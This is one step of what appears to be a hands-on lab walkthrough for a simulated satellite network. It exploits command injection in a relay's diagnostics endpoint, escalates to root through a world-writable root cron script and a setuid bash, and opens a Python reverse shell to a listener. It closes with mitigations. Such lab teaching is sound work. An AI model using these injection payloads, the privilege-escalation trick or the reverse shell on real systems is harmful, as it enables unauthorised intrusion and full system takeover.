# 05: Relay Injection & Privilege Escalation

> **Position:** satnet foothold, fleet key in hand (guide 04). Target: `ground-relay` —
> diagnostics API at `172.28.2.20:8088`. Goal: code execution on the one box legged into every
> satellite network, then root.

## Objective

Exploit an unsanitised command-injection bug in the relay's `/diagnostics/ping` endpoint to get
low-privilege code execution, then escalate to **root** via a world-writable script run by root
cron. Root on this box means a route to `sat-bravo` and `sat-charlie`.

---

## Background

`ground-relay` is the single container on `satnet`, `relay-bravo-net`, and `relay-charlie-net`
at once. Own it and the isolated satellites are suddenly reachable. Its HTTP API is TCP, so you
can hit it through your SOCKS pivot from Kali (`proxychains4 curl …`) or directly with `curl`
from the jump-host. Examples below use the jump-host.

---

## Steps

### 1. Recon the API

```bash
curl -s http://172.28.2.20:8088/status | python3 -m json.tool
```
```json
{"relay": "ground-relay", "compromised": false,
 "routes": [{"name": "bravo", "network": "relay-bravo-net", "reachable": false},
            {"name": "charlie", "network": "relay-charlie-net", "reachable": false}]}
```

The relay knows bravo and charlie exist but reports them unreachable — same as you. There is
also a `POST /diagnostics/ping`.

### 2. Prove the command injection

The ping endpoint shells out with the `host` value concatenated straight into the command:

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; id"}' | python3 -m json.tool
```
```
"output": "PING 127.0.0.1 ... 1 packets transmitted ...\nuid=1000(relaysvc) gid=1000(relaysvc) groups=1000(relaysvc)\n"
```

`id` ran. You have code execution — as the low-privilege `relaysvc` user.

### 3. Escalate to root via the writable root cron

The relay runs `/opt/relay/sync.sh` as **root every minute** (via `/etc/cron.d/relay-sync`), and
that script is **world-writable**. Overwrite it so root builds you a setuid-root shell:

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; printf \"#!/bin/sh\\ncp /bin/bash /tmp/rootbash\\nchmod 4755 /tmp/rootbash\\n\" > /opt/relay/sync.sh; echo WROTE; cat /opt/relay/sync.sh"}' \
  | python3 -m json.tool
```

Wait up to 60 seconds for cron to run it as root, then use the setuid shell:

```bash
sleep 60
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping \
  -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; /tmp/rootbash -p -c id"}' | python3 -m json.tool
```
```
"output": "... uid=1000(relaysvc) euid=0(root) ... "
```

`euid=0`. You are root on the relay. Every further command wraps in `/tmp/rootbash -p -c '…'`.

### 4. (Recommended) get an interactive root shell

Stateless curl-exec is painful for the Python you'll run in guides 06–07. Catch a shell on the
jump-host instead. On the **jump-host**: `nc -lvnp 4444`. Then fire a reverse shell from the
relay via the injection (the relay can reach the jump-host on satnet):

```bash
curl -s -X POST http://172.28.2.20:8088/diagnostics/ping -H 'Content-Type: application/json' \
  -d '{"host": "127.0.0.1; /tmp/rootbash -p -c \"python3 -c \\\"import socket,subprocess,os;s=socket.socket();s.connect((\\x27172.28.2.5\\x27,4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\\x27/bin/bash\\x27,\\x27-i\\x27])\\\"\"}'
```

Your `nc` listener now has an interactive **root** shell on `ground-relay`. (If the quoting
fights you, drop the Python to a file via one injection — `printf '…' > /tmp/s.py` — then run
`/tmp/rootbash -p -c 'python3 /tmp/s.py'`.)

### 5. Watch the dashboard light up

The instant `sync.sh` changed, `fleet-ops` detected the tamper: the **Relay topology** panel
flips `ground-relay` to COMPROMISED and its links to bravo/charlie light up, `/status` now
reports `compromised: true`, and an event-log line records it. The blast radius just became
fleet-wide — live, on screen.

---

## Vulnerability

- **OS command injection:** `/diagnostics/ping` passes user input to a shell unsanitised.
- **Writable root-cron script:** a world-writable file executed as root on a timer is a textbook
  local privilege escalation.
- **Over-connected host:** one container bridging three sensitive networks turns a single RCE
  into fleet-wide reach.

## Mitigation

| Control | Fix |
|---|---|
| No shell-out | Use a library/`subprocess` with an argument list, never `shell=True` on user input; validate host as an IP |
| Cron hygiene | Root-run scripts owned by root, mode `0755`, not world-writable; least-privilege cron |
| Segmentation | Don't bridge multiple satellite networks in one host; separate, firewalled relays |

## Real-World Parallel

Command injection in network-appliance management endpoints plus weak local hardening is a
recurring path from a foothold to full device control — and ground-segment relays that bridge
mission networks make that control catastrophic.

## Next Step

→ [06_bravo_charlie_pivot.md](06_bravo_charlie_pivot.md): from your root shell on the relay,
reach the isolated satellites and command them with the reused fleet key.
